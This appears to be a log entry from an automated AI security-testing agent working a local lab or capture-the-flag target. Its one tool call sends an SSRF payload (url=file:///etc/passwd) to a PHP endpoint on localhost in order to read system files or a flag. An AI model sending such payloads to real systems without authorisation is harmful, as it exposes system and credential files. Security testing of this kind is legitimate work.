# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试SSRF访问file协议读取本地文件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否返回/etc/passwd或flag内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=file:///etc/passwd","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"测试SSRF访问file协议读取本地文件","identifier":"ssrf_validation_path_traversal","next_movements":[{"id":"vuln_exploit","op":"done"}]}
```

